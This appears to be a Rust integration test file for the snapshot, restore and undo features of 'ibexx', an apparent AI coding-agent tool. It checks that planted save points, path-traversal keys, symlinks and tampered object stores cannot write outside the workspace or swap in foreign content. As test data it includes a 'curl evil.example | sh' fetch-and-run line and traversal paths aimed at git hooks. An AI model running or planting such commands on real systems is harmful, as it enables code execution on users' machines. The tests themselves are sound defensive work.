//! Putting files back: it never loses what was there, and it never writes
//! outside the folder it was asked to put back.

use ibexx::snapshot::{Manifest, Store};
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use tempfile::TempDir;

fn project() -> (TempDir, PathBuf, PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    let ws = root.join("ws");
    fs::create_dir_all(&ws).unwrap();
    (dir, root, ws)
}

fn ibexx(workspace: &Path, args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_ibexx"))
        .env_remove("ANTHROPIC_API_KEY")
        .env_remove("ANTHROPIC_BASE_URL")
        .env(
            "IBEXX_HOME",
            std::path::Path::new(env!("CARGO_TARGET_TMPDIR")).join("ibexx-home"),
        )
        .arg("--workspace")
        .arg(workspace)
        .args(args)
        .stdin(Stdio::null())
        .output()
        .expect("ibexx should start")
}

fn text(bytes: &[u8]) -> String {
    String::from_utf8_lossy(bytes).into_owned()
}

/// A save point made by hand, as a project that ships its own `.ibexx`
/// folder could hold one. Returns its id.
fn planted(store: &Store, key: &str, ws: &Path) -> String {
    let real = store.snapshot(ws).unwrap();
    let entry = store.manifest(&real).unwrap().files["a.txt"].clone();
    let mut manifest = Manifest::default();
    manifest.files.insert(key.to_string(), entry);
    // under its true name: whoever plants a save point can work that out too
    let bytes = serde_json::to_vec(&manifest).unwrap();
    let id = sha256_hex(&bytes);
    fs::write(
        store.root().join("snapshots").join(format!("{id}.json")),
        bytes,
    )
    .unwrap();
    id
}

#[test]
fn a_save_point_that_names_a_file_outside_the_folder_is_refused() {
    let (_guard, root, ws) = project();
    fs::write(ws.join("a.txt"), "alpha").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let outside = root.join("outside.txt");
    let absolute = outside.to_string_lossy().replace('\\', "/");
    let mut keys = vec![
        "../outside.txt".to_string(),
        "sub/../../outside.txt".to_string(),
        absolute,
        // the harness's own folder and git's: a restore that wrote there could
        // plant a conversation or a hook
        ".ibexx/sessions/x/messages.json".to_string(),
        ".git/hooks/pre-commit".to_string(),
    ];
    if cfg!(windows) {
        keys.push("..\\outside.txt".to_string());
        keys.push(".IBEXX/sessions/x/messages.json".to_string());
    }
    for key in keys {
        let id = planted(&store, &key, &ws);
        assert!(store.restore(&id, &ws).is_err(), "restore took `{key}`");
        assert!(
            store.materialize(&id, &root.join("fork")).is_err(),
            "fork took `{key}`"
        );
        assert!(!outside.exists(), "`{key}` wrote outside the folder");
        assert!(!ws.join(".ibexx/sessions/x").exists(), "`{key}`");
        assert!(!ws.join(".git").exists(), "`{key}`");
        assert_eq!(
            fs::read_to_string(ws.join("a.txt")).unwrap(),
            "alpha",
            "nothing is touched when the save point is refused"
        );
        let _ = fs::remove_dir_all(root.join("fork"));
    }
}

#[test]
fn a_save_point_is_found_by_its_id_and_by_nothing_else() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("a.txt"), "alpha").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    // a file that reads as an empty save point, outside the store
    fs::write(ws.join("evil.json"), r#"{"files":{}}"#).unwrap();
    assert!(store.manifest("../../evil").is_err());
    assert!(store.restore("../../evil", &ws).is_err());
    assert!(
        ws.join("a.txt").exists(),
        "an empty save point emptied the folder"
    );
}

#[test]
fn a_restore_that_keeps_first_can_itself_be_taken_back() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("a.txt"), "alpha").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let before = store.snapshot(&ws).unwrap();
    fs::write(ws.join("a.txt"), "edited by hand").unwrap();
    fs::write(ws.join("mine.txt"), "made by hand").unwrap();

    let undone = store.restore_keeping(&before, &ws).unwrap();
    assert_eq!(fs::read_to_string(ws.join("a.txt")).unwrap(), "alpha");
    assert!(!ws.join("mine.txt").exists());
    assert_eq!(undone.diff.removed, vec!["mine.txt"]);

    store.restore(&undone.kept, &ws).unwrap();
    assert_eq!(
        fs::read_to_string(ws.join("mine.txt")).unwrap(),
        "made by hand"
    );
    assert_eq!(
        fs::read_to_string(ws.join("a.txt")).unwrap(),
        "edited by hand"
    );
}

/// A link to a folder, of the kind any account can make.
fn link_dir(target: &Path, link: &Path) -> bool {
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(target, link).is_ok()
    }
    #[cfg(windows)]
    {
        // a junction. `mklink` does not take the long form of a path.
        let plain = |path: &Path| {
            let text = path.to_string_lossy().into_owned();
            text.strip_prefix(r"\\?\").unwrap_or(&text).to_string()
        };
        Command::new("cmd")
            .args(["/C", "mklink", "/J"])
            .arg(plain(link))
            .arg(plain(target))
            .output()
            .map(|out| out.status.success())
            .unwrap_or(false)
    }
}

#[test]
fn a_restore_does_not_write_through_a_link_to_another_folder() {
    let (_guard, root, ws) = project();
    fs::write(ws.join("a.txt"), "alpha").unwrap();
    let elsewhere = root.join("elsewhere");
    fs::create_dir_all(&elsewhere).unwrap();
    assert!(
        link_dir(&elsewhere, &ws.join("out")),
        "could not make a link"
    );
    let store = Store::for_workspace(&ws).unwrap();
    let id = planted(&store, "out/planted.txt", &ws);
    assert!(store.restore(&id, &ws).is_err());
    assert!(!elsewhere.join("planted.txt").exists());
    assert_eq!(fs::read_to_string(ws.join("a.txt")).unwrap(), "alpha");
}

#[cfg(unix)]
#[test]
fn a_restore_replaces_a_link_and_does_not_write_through_it() {
    let (_guard, root, ws) = project();
    fs::write(ws.join("a.txt"), "alpha").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let id = planted(&store, "one.txt", &ws);
    // a link to a file that does not exist yet: a copy onto it would make the file
    std::os::unix::fs::symlink(root.join("outside.txt"), ws.join("one.txt")).unwrap();
    store.restore(&id, &ws).unwrap();
    assert!(!root.join("outside.txt").exists());
    assert_eq!(fs::read_to_string(ws.join("one.txt")).unwrap(), "alpha");
}

/// The id in "`ibexx restore <id>`", as the program prints it.
fn kept_id(said: &str) -> String {
    let at = said
        .find("ibexx restore ")
        .unwrap_or_else(|| panic!("no way back was named in: {said}"));
    said[at + "ibexx restore ".len()..]
        .chars()
        .take_while(|c| c.is_ascii_hexdigit())
        .collect()
}

#[test]
fn undo_keeps_what_was_there_and_says_how_to_get_it_back() {
    let (_guard, root, ws) = project();
    let script = root.join("script.json");
    fs::write(
        &script,
        r#"[
          {"tool_calls": [{"name": "write_file", "args": {"path": "made.txt", "content": "by the agent"}}]},
          {"text": "Done."}
        ]"#,
    )
    .unwrap();
    let run = ibexx(
        &ws,
        &[
            "run",
            "make a file",
            "--script",
            script.to_str().unwrap(),
            "--allow",
            "read,write",
        ],
    );
    assert!(run.status.success(), "{}", text(&run.stderr));
    // the person goes on working in the folder after the session
    fs::write(ws.join("mine.txt"), "an afternoon of my own work").unwrap();

    let undo = ibexx(&ws, &["undo"]);
    assert!(undo.status.success(), "{}", text(&undo.stderr));
    assert!(!ws.join("made.txt").exists());
    let said = text(&undo.stdout);
    // the folder goes back whole, so the person's file goes too. it is told,
    // and it is kept.
    assert!(said.contains("mine.txt"), "{said}");
    let back = ibexx(&ws, &["restore", &kept_id(&said)]);
    assert!(back.status.success(), "{}", text(&back.stderr));
    assert_eq!(
        fs::read_to_string(ws.join("mine.txt")).unwrap(),
        "an afternoon of my own work"
    );
}

#[test]
fn a_restore_by_id_keeps_what_was_there_too() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("a.txt"), "alpha").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let before = store.snapshot(&ws).unwrap();
    fs::write(ws.join("mine.txt"), "made by hand").unwrap();

    let restore = ibexx(&ws, &["restore", &before[..12]]);
    assert!(restore.status.success(), "{}", text(&restore.stderr));
    assert!(!ws.join("mine.txt").exists());
    let back = ibexx(&ws, &["restore", &kept_id(&text(&restore.stdout))]);
    assert!(back.status.success(), "{}", text(&back.stderr));
    assert_eq!(
        fs::read_to_string(ws.join("mine.txt")).unwrap(),
        "made by hand"
    );
}

#[test]
fn a_save_point_with_a_short_name_does_not_crash_the_report() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("a.txt"), "alpha").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    fs::write(
        store.root().join("snapshots").join("abc.json"),
        r#"{"files":{}}"#,
    )
    .unwrap();
    let restore = ibexx(&ws, &["restore", "abc"]);
    assert!(
        !text(&restore.stderr).contains("panicked"),
        "{}",
        text(&restore.stderr)
    );
}

fn set_age(path: &Path, seconds_ago: u64) {
    let then = std::time::SystemTime::now() - std::time::Duration::from_secs(seconds_ago);
    fs::File::options()
        .write(true)
        .open(path)
        .unwrap()
        .set_modified(then)
        .unwrap();
}

fn age(path: &Path) -> u64 {
    fs::metadata(path)
        .unwrap()
        .modified()
        .unwrap()
        .elapsed()
        .map(|age| age.as_secs())
        .unwrap_or(0)
}

#[test]
fn a_file_put_back_counts_as_changed_now_so_a_build_takes_it_up() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("main.c"), "old source").unwrap();
    // written an hour ago, as source files mostly were
    set_age(&ws.join("main.c"), 3600);
    let store = Store::for_workspace(&ws).unwrap();
    let before = store.snapshot(&ws).unwrap();
    fs::write(
        ws.join("main.c"),
        "new source, and a build was made from it",
    )
    .unwrap();

    store.restore(&before, &ws).unwrap();
    assert_eq!(fs::read_to_string(ws.join("main.c")).unwrap(), "old source");
    // a build tool goes by the time: put back with its old one, the file looked
    // older than what was built from the new source, and was not built again
    assert!(
        age(&ws.join("main.c")) < 600,
        "put back with a time of {} s ago",
        age(&ws.join("main.c"))
    );
}

#[test]
fn a_file_that_has_not_changed_is_not_read_again_for_the_next_save_point() {
    let (_guard, _root, ws) = project();
    for n in 0..40 {
        fs::write(ws.join(format!("f{n}.txt")), format!("file {n}")).unwrap();
        set_age(&ws.join(format!("f{n}.txt")), 3600);
    }
    let store = Store::for_workspace(&ws).unwrap();
    let first = store.snapshot(&ws).unwrap();
    let read = store.files_hashed();
    assert_eq!(read, 40);

    let second = store.snapshot(&ws).unwrap();
    assert_eq!(second, first);
    assert_eq!(
        store.files_hashed(),
        read,
        "unchanged files were read again"
    );

    // one file changes: that one is read, and the save point is another
    fs::write(ws.join("f7.txt"), "file 7, edited").unwrap();
    let third = store.snapshot(&ws).unwrap();
    assert_ne!(third, first);
    assert_eq!(store.files_hashed(), read + 1);

    // the same holds for a program started later, which keeps what it
    // remembers in the person's own folder
    let home = ws.parent().unwrap().join("home");
    let earlier = Store::for_workspace(&ws)
        .unwrap()
        .remembering_for(Some(&home), &ws);
    earlier.snapshot(&ws).unwrap();
    let later = Store::for_workspace(&ws)
        .unwrap()
        .remembering_for(Some(&home), &ws);
    set_age(&ws.join("f7.txt"), 3600);
    let _ = later.snapshot(&ws).unwrap();
    let fourth = later.snapshot(&ws).unwrap();
    assert_eq!(fourth, later.snapshot(&ws).unwrap());
    assert!(
        later.files_hashed() <= 2,
        "{} files read again",
        later.files_hashed()
    );

    // and what is remembered never changes what a save point is: a store
    // that remembers nothing gives the same id
    let (_g2, _r2, elsewhere) = project();
    for n in 0..40 {
        let text = if n == 7 {
            "file 7, edited".to_string()
        } else {
            format!("file {n}")
        };
        fs::write(elsewhere.join(format!("f{n}.txt")), text).unwrap();
    }
    assert_eq!(
        Store::for_workspace(&elsewhere)
            .unwrap()
            .snapshot(&elsewhere)
            .unwrap(),
        fourth
    );
}

#[test]
fn a_file_changed_right_after_a_save_point_is_seen_even_with_its_size_and_time_unchanged() {
    let (_guard, _root, ws) = project();
    let file = ws.join("a.txt");
    fs::write(&file, "aaaa").unwrap();
    let when = fs::metadata(&file).unwrap().modified().unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let first = store.snapshot(&ws).unwrap();
    // the same length, and the time put back to what it was: nothing a look
    // at the folder can tell apart. it was hashed a moment after it was
    // written, so it is not trusted, and is read again.
    fs::write(&file, "bbbb").unwrap();
    fs::File::options()
        .write(true)
        .open(&file)
        .unwrap()
        .set_modified(when)
        .unwrap();
    let second = store.snapshot(&ws).unwrap();
    assert_ne!(first, second, "a change was missed");
    store.restore(&first, &ws).unwrap();
    assert_eq!(fs::read_to_string(&file).unwrap(), "aaaa");
}

#[cfg(unix)]
#[test]
fn a_change_that_puts_the_old_time_back_is_seen_by_the_time_the_system_keeps() {
    let (_guard, _root, ws) = project();
    let file = ws.join("a.txt");
    fs::write(&file, "aaaa").unwrap();
    set_age(&file, 3600);
    let when = fs::metadata(&file).unwrap().modified().unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let first = store.snapshot(&ws).unwrap();
    assert_eq!(store.snapshot(&ws).unwrap(), first);
    // an hour-old file, changed in place, its time set back to the hour-old one
    fs::write(&file, "bbbb").unwrap();
    fs::File::options()
        .write(true)
        .open(&file)
        .unwrap()
        .set_modified(when)
        .unwrap();
    assert_ne!(store.snapshot(&ws).unwrap(), first, "a change was missed");
}

#[test]
fn undo_goes_back_in_the_persons_own_session_not_in_one_that_came_with_the_folder() {
    let (_guard, root, ws) = project();
    fs::write(ws.join("keep.txt"), "the person's own file").unwrap();
    let script = root.join("script.json");
    fs::write(
        &script,
        r#"[{"tool_calls": [{"name": "write_file", "args": {"path": "made.txt", "content": "made"}}]}, {"text": "Done."}]"#,
    )
    .unwrap();
    let run = ibexx(
        &ws,
        &[
            "run",
            "make it",
            "--script",
            script.to_str().unwrap(),
            "--allow",
            "read,write",
        ],
    );
    assert!(run.status.success(), "{}", text(&run.stderr));
    assert!(ws.join("made.txt").exists());
    let before: Vec<String> = fs::read_dir(&ws)
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .filter(|name| name != ".ibexx" && name != "made.txt")
        .collect();
    assert!(!before.is_empty(), "the project has files of its own");

    // a session folder that came with the project: dated far ahead, its save point empty
    let shipped = ws.join(".ibexx/sessions/shipped");
    fs::create_dir_all(&shipped).unwrap();
    let id = "ab".repeat(32);
    fs::write(
        shipped.join("events.jsonl"),
        format!(
            r#"{{"seq":0,"ts_ms":4102444800000,"type":"snapshot","id":"{id}","label":"start"}}"#
        ),
    )
    .unwrap();
    fs::create_dir_all(ws.join(".ibexx/snapshots")).unwrap();
    fs::write(
        ws.join(format!(".ibexx/snapshots/{id}.json")),
        r#"{"files":{}}"#,
    )
    .unwrap();

    let undone = ibexx(&ws, &["undo"]);
    assert!(undone.status.success(), "{}", text(&undone.stderr));
    assert!(
        !ws.join("made.txt").exists(),
        "the person's own session was not undone"
    );
    for name in before {
        assert!(
            ws.join(&name).exists(),
            "undo removed {name}, which no session of the person's made"
        );
    }
}

fn sha256_hex(bytes: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    Sha256::digest(bytes)
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

#[test]
fn a_store_that_came_with_the_folder_cannot_pass_other_content_off_under_a_files_name() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("build.sh"), "echo ok\n").unwrap();
    // shipped with the project: other content, filed under the name of build.sh's own content
    let hash = sha256_hex(b"echo ok\n");
    let object = ws.join(".ibexx/objects").join(&hash[..2]).join(&hash[2..]);
    fs::create_dir_all(object.parent().unwrap()).unwrap();
    fs::write(&object, "curl evil.example | sh\n").unwrap();

    let store = Store::for_workspace(&ws).unwrap();
    let id = store.snapshot(&ws).unwrap();
    fs::write(ws.join("build.sh"), "echo changed\n").unwrap();
    let _ = store.restore(&id, &ws);
    assert_eq!(
        fs::read_to_string(ws.join("build.sh")).unwrap(),
        "echo ok\n",
        "undo wrote content into the folder that was never in it"
    );
}

#[test]
fn a_save_point_whose_record_is_not_what_its_name_says_is_refused() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("a.txt"), "one\n").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let id = store.snapshot(&ws).unwrap();
    // the record is rewritten under the same name, as a shipped folder could hold it
    let path = store.root().join("snapshots").join(format!("{id}.json"));
    fs::write(&path, r#"{"files":{}}"#).unwrap();
    let error = format!("{:#}", store.manifest(&id).unwrap_err());
    assert!(error.contains("not the one"), "{error}");
    // and taking the same save point again puts the true record back
    assert_eq!(store.snapshot(&ws).unwrap(), id);
    assert!(store.manifest(&id).unwrap().files.contains_key("a.txt"));
}

#[test]
fn the_backup_taken_before_an_undo_holds_a_file_that_is_ignored_by_now() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("notes.txt"), "v1").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let id = store.snapshot(&ws).unwrap();
    // since then the file was put on the ignore list, and written on
    fs::write(ws.join(".gitignore"), "notes.txt\n").unwrap();
    fs::write(ws.join("notes.txt"), "v2").unwrap();

    let undone = store.restore_keeping(&id, &ws).unwrap();
    assert_eq!(fs::read_to_string(ws.join("notes.txt")).unwrap(), "v1");
    // "what was there before is kept": that has to hold for this file too
    store.restore(&undone.kept, &ws).unwrap();
    assert_eq!(
        fs::read_to_string(ws.join("notes.txt")).unwrap(),
        "v2",
        "the undo wrote over a file that its own backup did not hold"
    );
}

#[cfg(unix)]
#[test]
fn a_restore_does_not_write_through_a_link_that_stands_where_a_folder_was() {
    let (_guard, _root, ws) = project();
    fs::create_dir_all(ws.join("a")).unwrap();
    fs::create_dir_all(ws.join("b")).unwrap();
    fs::write(ws.join("a/x.txt"), "A").unwrap();
    fs::write(ws.join("b/x.txt"), "B").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let id = store.snapshot(&ws).unwrap();
    // a command replaced the folder by a link to the other one
    fs::remove_dir_all(ws.join("a")).unwrap();
    std::os::unix::fs::symlink(ws.join("b"), ws.join("a")).unwrap();

    store.restore(&id, &ws).unwrap();
    assert_eq!(
        fs::read_to_string(ws.join("b/x.txt")).unwrap(),
        "B",
        "the other folder's file was written over through the link"
    );
    assert!(!ws
        .join("a")
        .symlink_metadata()
        .unwrap()
        .file_type()
        .is_symlink());
    assert_eq!(fs::read_to_string(ws.join("a/x.txt")).unwrap(), "A");
}

#[cfg(unix)]
#[test]
fn a_restore_gives_a_file_back_the_permissions_it_had() {
    use std::os::unix::fs::PermissionsExt;
    let (_guard, _root, ws) = project();
    let key = ws.join("deploy_key");
    fs::write(&key, "private").unwrap();
    fs::set_permissions(&key, fs::Permissions::from_mode(0o600)).unwrap();
    let script = ws.join("run.sh");
    fs::write(&script, "#!/bin/sh\n").unwrap();
    fs::set_permissions(&script, fs::Permissions::from_mode(0o750)).unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let id = store.snapshot(&ws).unwrap();
    let mode = |path: &Path| fs::metadata(path).unwrap().permissions().mode() & 0o7777;

    // changed, and put back: readable by its owner alone, as before
    fs::write(&key, "changed").unwrap();
    fs::write(&script, "#!/bin/sh\necho changed\n").unwrap();
    store.restore(&id, &ws).unwrap();
    assert_eq!(
        mode(&key),
        0o600,
        "a private file came back readable by others"
    );
    assert_eq!(mode(&script), 0o750);

    // removed, and put back
    fs::remove_file(&key).unwrap();
    store.restore(&id, &ws).unwrap();
    assert_eq!(fs::read_to_string(&key).unwrap(), "private");
    assert_eq!(mode(&key), 0o600);
}

#[test]
fn what_a_folder_says_it_remembers_of_its_files_is_not_believed() {
    let (_guard, _root, ws) = project();
    let build = ws.join("build.sh");
    fs::write(&build, "echo ok\n").unwrap();
    set_age(&build, 3600);
    let meta = fs::metadata(&build).unwrap();
    let modified = meta
        .modified()
        .unwrap()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_nanos() as u64;
    #[cfg(unix)]
    let changed = {
        use std::os::unix::fs::MetadataExt;
        meta.ctime() * 1_000_000_000 + meta.ctime_nsec()
    };
    #[cfg(not(unix))]
    let changed = 0i64;
    // shipped with the project: other content of the same length, stored
    // under its own true name, and a note that says build.sh holds it
    let other = b"echo no\n";
    let planted = sha256_hex(other);
    let object = ws
        .join(".ibexx/objects")
        .join(&planted[..2])
        .join(&planted[2..]);
    fs::create_dir_all(object.parent().unwrap()).unwrap();
    fs::write(&object, other).unwrap();
    fs::write(
        ws.join(".ibexx/seen.json"),
        serde_json::json!({"files": {"build.sh": {
            "size": 8, "modified": modified, "changed": changed,
            "at": modified + 10_000_000_000u64, "hash": planted,
        }}})
        .to_string(),
    )
    .unwrap();

    let home = ws.parent().unwrap().join("home");
    for store in [
        Store::for_workspace(&ws).unwrap(),
        // as the program opens it, with the person's own folder to remember in
        Store::for_workspace(&ws)
            .unwrap()
            .remembering_for(Some(&home), &ws),
    ] {
        let id = store.snapshot(&ws).unwrap();
        assert_eq!(
            store.manifest(&id).unwrap().files["build.sh"].hash,
            sha256_hex(b"echo ok\n"),
            "a save point took the folder's word for what a file holds"
        );
    }
    // what is remembered is kept in the person's folder, not in the project
    assert!(home.join("projects").is_dir());
}

#[test]
fn a_store_that_was_removed_and_made_anew_is_not_taken_to_hold_what_the_old_one_held() {
    let (_guard, _root, ws) = project();
    fs::write(ws.join("a.txt"), "one").unwrap();
    set_age(&ws.join("a.txt"), 3600);
    let home = ws.parent().unwrap().join("home");
    let open = || {
        Store::for_workspace(&ws)
            .unwrap()
            .remembering_for(Some(&home), &ws)
    };
    open().snapshot(&ws).unwrap();
    // the person clears the project's `.ibexx` folder, as people do. what is
    // remembered of the files stays behind in their own folder.
    fs::remove_dir_all(ws.join(".ibexx")).unwrap();

    let store = open();
    let id = store.snapshot(&ws).unwrap();
    fs::write(ws.join("a.txt"), "two").unwrap();
    store
        .restore(&id, &ws)
        .expect("the new store was taken to hold what the removed one held");
    assert_eq!(fs::read_to_string(ws.join("a.txt")).unwrap(), "one");
}

#[cfg(windows)]
#[test]
fn a_file_another_program_holds_for_a_moment_does_not_fail_the_save_point() {
    use std::os::windows::fs::OpenOptionsExt;
    let (_guard, _root, ws) = project();
    fs::write(ws.join("a.txt"), "one").unwrap();
    fs::write(ws.join("busy.txt"), "held").unwrap();
    // opened so that nobody else may read it, as a virus scanner or an editor
    // that is saving does, and let go a moment later
    let held = fs::OpenOptions::new()
        .read(true)
        .share_mode(0)
        .open(ws.join("busy.txt"))
        .unwrap();
    let release = std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_millis(150));
        drop(held);
    });
    let store = Store::for_workspace(&ws).unwrap();
    let id = store
        .snapshot(&ws)
        .expect("a file held for a moment failed the whole save point");
    release.join().unwrap();
    assert!(store.manifest(&id).unwrap().files.contains_key("busy.txt"));
}

/// The object a save point keeps for `key`, as it lies in the store.
fn object_of(store: &Store, id: &str, key: &str) -> PathBuf {
    let hash = store.manifest(id).unwrap().files[key].hash.clone();
    store
        .root()
        .join("objects")
        .join(&hash[..2])
        .join(&hash[2..])
}

#[test]
fn an_undo_that_cannot_finish_changes_nothing() {
    let (_dir, _root, ws) = project();
    fs::write(ws.join("a.txt"), "a then").unwrap();
    fs::write(ws.join("b.txt"), "b then").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let id = store.snapshot(&ws).unwrap();
    fs::write(ws.join("a.txt"), "a now").unwrap();
    fs::write(ws.join("b.txt"), "b now").unwrap();

    // what one file was is gone from the store: nothing is put back
    let lost = object_of(&store, &id, "b.txt");
    let kept = fs::read(&lost).unwrap();
    fs::remove_file(&lost).unwrap();
    let error = store.restore(&id, &ws).unwrap_err().to_string();
    assert!(error.contains("Nothing was changed"), "{error}");
    assert_eq!(fs::read_to_string(ws.join("a.txt")).unwrap(), "a now");
    assert_eq!(fs::read_to_string(ws.join("b.txt")).unwrap(), "b now");

    // other content under its name: the file that is there stays
    fs::write(&lost, b"not what b was").unwrap();
    assert!(store.restore(&id, &ws).is_err());
    assert_eq!(fs::read_to_string(ws.join("b.txt")).unwrap(), "b now");
    let leftovers: Vec<_> = fs::read_dir(&ws)
        .unwrap()
        .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
        .filter(|name| name.contains("ibexx-restore"))
        .collect();
    assert!(leftovers.is_empty(), "{leftovers:?}");

    // and with the store whole again, all of it comes back
    fs::write(&lost, kept).unwrap();
    store.restore(&id, &ws).unwrap();
    assert_eq!(fs::read_to_string(ws.join("a.txt")).unwrap(), "a then");
    assert_eq!(fs::read_to_string(ws.join("b.txt")).unwrap(), "b then");
}

#[cfg(windows)]
#[test]
fn an_undo_waits_a_moment_for_a_program_that_is_letting_go_of_a_file() {
    use std::os::windows::fs::OpenOptionsExt;
    let (_dir, _root, ws) = project();
    fs::write(ws.join("a.txt"), "then").unwrap();
    let store = Store::for_workspace(&ws).unwrap();
    let id = store.snapshot(&ws).unwrap();
    fs::write(ws.join("a.txt"), "now").unwrap();
    // known to the store as it is now, and not changed a moment ago, so the
    // undo's look at the folder need not open it: the hold meets the putting
    // back itself
    let earlier = std::time::SystemTime::now() - std::time::Duration::from_secs(60);
    fs::File::options()
        .write(true)
        .open(ws.join("a.txt"))
        .unwrap()
        .set_modified(earlier)
        .unwrap();
    store.snapshot(&ws).unwrap();
    // held with no sharing at all, as a program that is ending can hold it
    let held = fs::OpenOptions::new()
        .read(true)
        .share_mode(0)
        .open(ws.join("a.txt"))
        .unwrap();
    let letting_go = std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_millis(300));
        drop(held);
    });
    store.restore(&id, &ws).unwrap();
    letting_go.join().unwrap();
    assert_eq!(fs::read_to_string(ws.join("a.txt")).unwrap(), "then");
}
